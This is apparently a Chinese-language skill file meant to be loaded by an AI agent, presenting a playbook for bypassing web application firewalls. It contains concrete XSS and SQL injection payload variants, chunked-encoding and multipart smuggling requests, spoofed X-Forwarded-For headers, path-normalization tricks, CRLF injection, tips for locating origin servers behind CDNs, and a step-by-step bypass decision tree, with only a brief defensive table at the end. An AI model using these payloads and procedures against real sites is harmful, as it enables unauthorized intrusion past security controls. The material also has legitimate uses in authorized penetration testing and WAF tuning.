---
name: waf-bypass-techniques
description: >-
  WAF 绕过方法论与通用规避技术。适用于 Web 应用防火墙
  拦截注入 payload（SQLi、XSS、RCE）时，需要利用编码、
  协议层技巧或特定 WAF 弱点构造绕过的情况。
---

# SKILL: WAF 绕过技术 — 规避打法手册

> **AI LOAD INSTRUCTION**：涵盖 WAF 识别、通用绕过类别（编码、协议滥用、HTTP/2、参数污染）以及决策树。对于特定产品的绕过（Cloudflare、AWS WAF、ModSecurity、Akamai 等），请加载 [WAF_PRODUCT_MATRIX.md](./WAF_PRODUCT_MATRIX.md)。基础模型常常只建议基础编码，却忽略了协议层绕过和 WAF 的行为怪癖。

## 0. 相关路由

- [sqli-sql-injection](../sqli-sql-injection/SKILL.md)，用于绕过 WAF 后投递的 payload
- [xss-cross-site-scripting](../xss-cross-site-scripting/SKILL.md)，用于需要规避 WAF 的 XSS payload
- [request-smuggling](../request-smuggling/SKILL.md)，当请求走私可以完全让请求绕过 WAF 时
- [http-parameter-pollution](../http-parameter-pollution/SKILL.md)，HPP 本身就是一种 WAF 绕过原语
- [csp-bypass-advanced](../csp-bypass-advanced/SKILL.md)，当 WAF 拦截内联脚本但存在 CSP 绕过途径时
- [ghost-bits-cast-attack](../ghost-bits-cast-attack/SKILL.md)，**仅适用于 Java 后端** — 当上述所有编码技巧都被拦截时，使用 Ghost Bits：Java 将 16 位 `char` 收窄为 8 位 `byte`，可为每个危险 ASCII 字节产生 255 种 Unicode 绕过变体；从而在 Tomcat、Spring、Jetty、Jackson、Fastjson、BCEL 等组件上重新启用已被 WAF 修补的 CVE

### 产品特定参考

当你需要针对 Cloudflare、AWS WAF、ModSecurity CRS、Akamai、Imperva、F5 BIG-IP 或 Sucuri 的产品级绕过技术时，请加载 [WAF_PRODUCT_MATRIX.md](./WAF_PRODUCT_MATRIX.md)。

---

## 1. 阶段 0 — 识别 WAF

在绕过之前，先搞清楚你要面对的是什么。

### 1.1 工具

| 工具 | 用法 |
|---|---|
| `wafw00f target.com` | 从响应头/行为指纹识别 WAF 厂商 |
| `nmap --script=http-waf-detect` | 用于 WAF 检测的 NSE 脚本 |
| 手动检查响应头 | `Server`、`X-CDN`、`X-Cache`、`cf-ray` (Cloudflare)、`x-sucuri-id`、`x-akamai-*` |

### 1.2 行为指纹识别

```
1. Send benign request → record baseline response (status, headers, body size)
2. Send obvious attack: /?q=<script>alert(1)</script>
3. Compare: 403? Custom block page? Redirect? Connection reset?
4. Block page content reveals WAF: "Cloudflare", "Access Denied (Imperva)", "ModSecurity"
5. If transparent proxy: check response time difference (WAF adds latency)
```

---

## 2. 通用绕过类别

### 2.1 编码绕过

| 技术 | 示例 | 绕过对象 |
|---|---|---|
| URL 编码 | `%3Cscript%3E` | 基础字符串匹配 |
| 双重 URL 编码 | `%253Cscript%253E` | 只解码一次的 WAF、解码两次的应用 |
| Unicode 编码 | `%u003Cscript%u003E` | IIS 特有的 Unicode 规范化 |
| HTML 实体 | `&#60;script&#62;` 或 `&#x3c;script&#x3e;` | 不执行 HTML 实体解码的 WAF |
| 十六进制编码（SQL） | `0x756E696F6E` = `union` | 匹配 SQL 关键字的 WAF |
| 八进制编码 | `\74script\76` | 罕见，但部分解析器会处理 |
| 超长 UTF-8 | `%C0%BC`（`<` 的非法编码） | 对 UTF-8 处理宽松的旧式解析器 |
| 混合大小写 | `SeLeCt`、`uNiOn` | 区分大小写的规则匹配 |
| 空字节 | `sel%00ect` | 在空字节处停止解析的 WAF |

### 2.2 分块传输编码

将 payload 拆分到多个 HTTP 分块中，使单个分块不包含被拦截的模式：

```http
POST /search HTTP/1.1
Transfer-Encoding: chunked

3
sel
3
ect
1
 
4
from
0

```

检查完整 body 的 WAF 可能在匹配前没有重组分块。

### 2.3 HTTP/2 二进制格式绕过

HTTP/2 以二进制 HPACK 编码帧传输头部。某些 WAF 只在下调为 HTTP/1.1 之后才检查：

- 头部名称可以包含 HTTP/1.1 中非法的字符
- 伪头部（`:method`、`:path`）可绕过基于头部的 WAF 规则
- H2 → H1 降级可能引入请求走私（参见 [request-smuggling](../request-smuggling/SKILL.md)）

### 2.4 HTTP 参数污染（HPP）

不同服务器对重复参数的处理方式不同：

| 服务器 | 对 `?a=1&a=2` 的行为 |
|---|---|
| PHP/Apache | 取最后一个值：`a=2` |
| ASP.NET/IIS | 拼接：`a=1,2` |
| Python/Flask | 取第一个值：`a=1` |
| Node.js/Express | 数组：`a=[1,2]` |

WAF 检查 `a=1`（无害），应用使用 `a=2`（恶意）。或者组合：`a=sel&a=ect` → ASP.NET 看到 `a=sel,ect`。

### 2.5 IP 来源伪造（绕过基于 IP 的规则）

部分 WAF/应用信任以下头部作为客户端 IP：

```
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Originating-IP: 127.0.0.1
True-Client-IP: 127.0.0.1
CF-Connecting-IP: 127.0.0.1
X-Client-IP: 127.0.0.1
Forwarded: for=127.0.0.1
```

使用场景：WAF 将内部 IP 加入白名单，或按来源使用不同的规则集。

### 2.6 路径规范化技巧

| 技术 | 示例 | 效果 |
|---|---|---|
| 点段 | `/./admin` 或 `/../target/admin` | WAF 看到的路径与应用不同 |
| 双斜杠 | `//admin` | 某些规范化器会合并，WAF 可能不会 |
| 对路径做 URL 编码 | `/%61dmin` | WAF 看到编码形式，应用会解码 |
| 路径中的空字节 | `/admin%00.jpg` | 旧式：应用在空字节处截断，WAF 看到 .jpg |
| 反斜杠（IIS） | `/admin\..\/secret` | IIS 将 `\` 视为 `/` |
| 末尾点/空格 | `/admin.` 或 `/admin%20` | 操作系统级规范化（Windows） |
| 分号（Tomcat） | `/admin;jsessionid=x` | Tomcat 去除 `;` 之后的内容，WAF 可能不会 |

### 2.7 Content-Type 操纵

WAF 通常具有按格式区分的解析器。切换 Content-Type 可以绕过规则：

```
Default:  Content-Type: application/x-www-form-urlencoded  → WAF parses params
Switch:   Content-Type: application/json  → WAF may not parse JSON body
Switch:   Content-Type: multipart/form-data  → WAF may not inspect all parts
Switch:   Content-Type: text/xml  → WAF expects XML, payload in different format
```

**技巧**：如果应用同时接受 JSON 和 form-urlencoded，就使用 JSON — WAF 的 JSON 检查规则通常较弱。

### 2.8 Multipart 边界滥用

```http
Content-Type: multipart/form-data; boundary=----WAFBypass

------WAFBypass
Content-Disposition: form-data; name="q"

<script>alert(1)</script>
------WAFBypass--
```

变体：超长边界字符串、含特殊字符的边界、缺少结尾边界、嵌套 multipart。

### 2.9 换行与空白注入

```sql
-- SQL keyword splitting
SEL
ECT * FROM users

-- SQL comment insertion
SEL/**/ECT * FR/**/OM users
UN/**/ION SEL/**/ECT 1,2,3

-- Tab/vertical tab as separator
SELECT\t*\tFROM\tusers
```

### 2.10 关键字拆分与替代语法

| 被拦截 | 替代形式 |
|---|---|
| `UNION SELECT` | `UNION ALL SELECT`、`UNION DISTINCT SELECT` |
| `OR 1=1` | `OR 2>1`、`OR 'a'='a'`、`||1` |
| `<script>` | `<svg/onload=alert(1)>`、`<img src=x onerror=alert(1)>` |
| `alert(1)` | `prompt(1)`、`confirm(1)`、`print()`（Chrome） |
| `eval()` | `Function('code')()`、`setTimeout('code',0)` |
| `' OR '1'='1` | `' OR 1-- -`、`'\|\|'1` |
| `SLEEP(5)` | `BENCHMARK(5000000,SHA1('x'))`、`pg_sleep(5)` |

---

## 3. 协议层绕过技术

### 3.1 请求行滥用

```http
GET /path?q=attack HTTP/1.1    ← WAF inspects
```

对比

```http
GET http://target.com/path?q=attack HTTP/1.1   ← Absolute URI: some WAFs miss the path
```

### 3.2 通过 CRLF 进行头部注入

如果 WAF 检查原始头部，但应用会处理注入的头部：

```
X-Custom: value\r\nX-Forwarded-For: 127.0.0.1
```

### 3.3 连接状态绕过

```
1. Establish connection through WAF (normal request)
2. On same keep-alive connection, send attack request
3. Some WAFs reduce inspection on subsequent requests in same connection
```

---

## 4. WAF 绕过决策树

```
Payload blocked by WAF?
├── Identify WAF (wafw00f, response headers, block page)
│
├── Try encoding bypasses
│   ├── URL encode payload → still blocked?
│   ├── Double URL encode → still blocked?
│   ├── Unicode/overlong UTF-8 → still blocked?
│   ├── Mixed case keywords → still blocked?
│   └── HTML entities (for XSS) → still blocked?
│
├── Try protocol-level bypasses
│   ├── Switch Content-Type (JSON, multipart, XML)
│   │   └── App accepts alternate format? → re-send payload
│   ├── HTTP Parameter Pollution (duplicate params)
│   ├── Chunked Transfer-Encoding to split payload
│   ├── HTTP/2 direct if available (binary framing bypass)
│   └── Request line: absolute URI format
│
├── Try path-based bypasses
│   ├── Path normalization (/./path, //path, ;param)
│   ├── Different HTTP method (POST vs PUT vs PATCH)
│   └── Alternate endpoint serving same function
│
├── Try payload mutation
│   ├── SQL: comments (/**/), alternative functions, hex literals
│   ├── XSS: alternative tags/events, JS template literals
│   ├── RCE: wildcard abuse, string concatenation, variable expansion
│   └── Check WAF_PRODUCT_MATRIX.md for vendor-specific mutations
│
├── Try IP-source bypass
│   ├── X-Forwarded-For / True-Client-IP spoofing
│   ├── Access origin server directly (bypass CDN)
│   └── Find origin IP (Shodan, historical DNS, email headers)
│
└── Try request smuggling to skip WAF entirely
    └── See ../request-smuggling/SKILL.md
```

---

## 5. 常见错误与技巧笔记

1. **用实际利用来测试绕过，而不只是看 200 OK**：WAF 可能返回 200，但静默地剥离了 payload。
2. **WAF 往往有大小限制**：非常大的请求体（取决于 WAF，>8KB–128KB）可能完全绕过检查。
3. **限速 ≠ WAF**：收到 429 是限速，不是 payload 拦截。需要不同的绕过方式。
4. **CDN 缓存**：如果 WAF 位于 CDN 层，缓存的响应会在后续请求中绕过 WAF。用干净的请求污染缓存，然后利用缓存。
5. **直接访问源站**：如果你找到了 CDN/WAF 后面的源站 IP，直接连接 — WAF 被完全绕过。
6. **Multipart 文件上传字段**：WAF 往往会跳过对 multipart 上传中文件内容的检查 — 如果被回显，可将 payload 嵌入文件名或文件内容中。

---

## 6. 防御视角

| 措施 | 说明 |
|---|---|
| WAF + 应用层输入校验 | WAF 只是一层，不是修复方案 |
| 参数化查询 | 无论是否有 WAF 都能消除 SQLi |
| CSP + 输出编码 | 无论是否有 WAF 都能消除 XSS |
| 定期更新 WAF 规则 | 厂商签名总是滞后于新绕过 |
| 默认拒绝，而非黑名单 | 使用合法输入模式的白名单 |
| 对 WAF 拦截记录日志并告警 | 绕过尝试在日志中可见 |
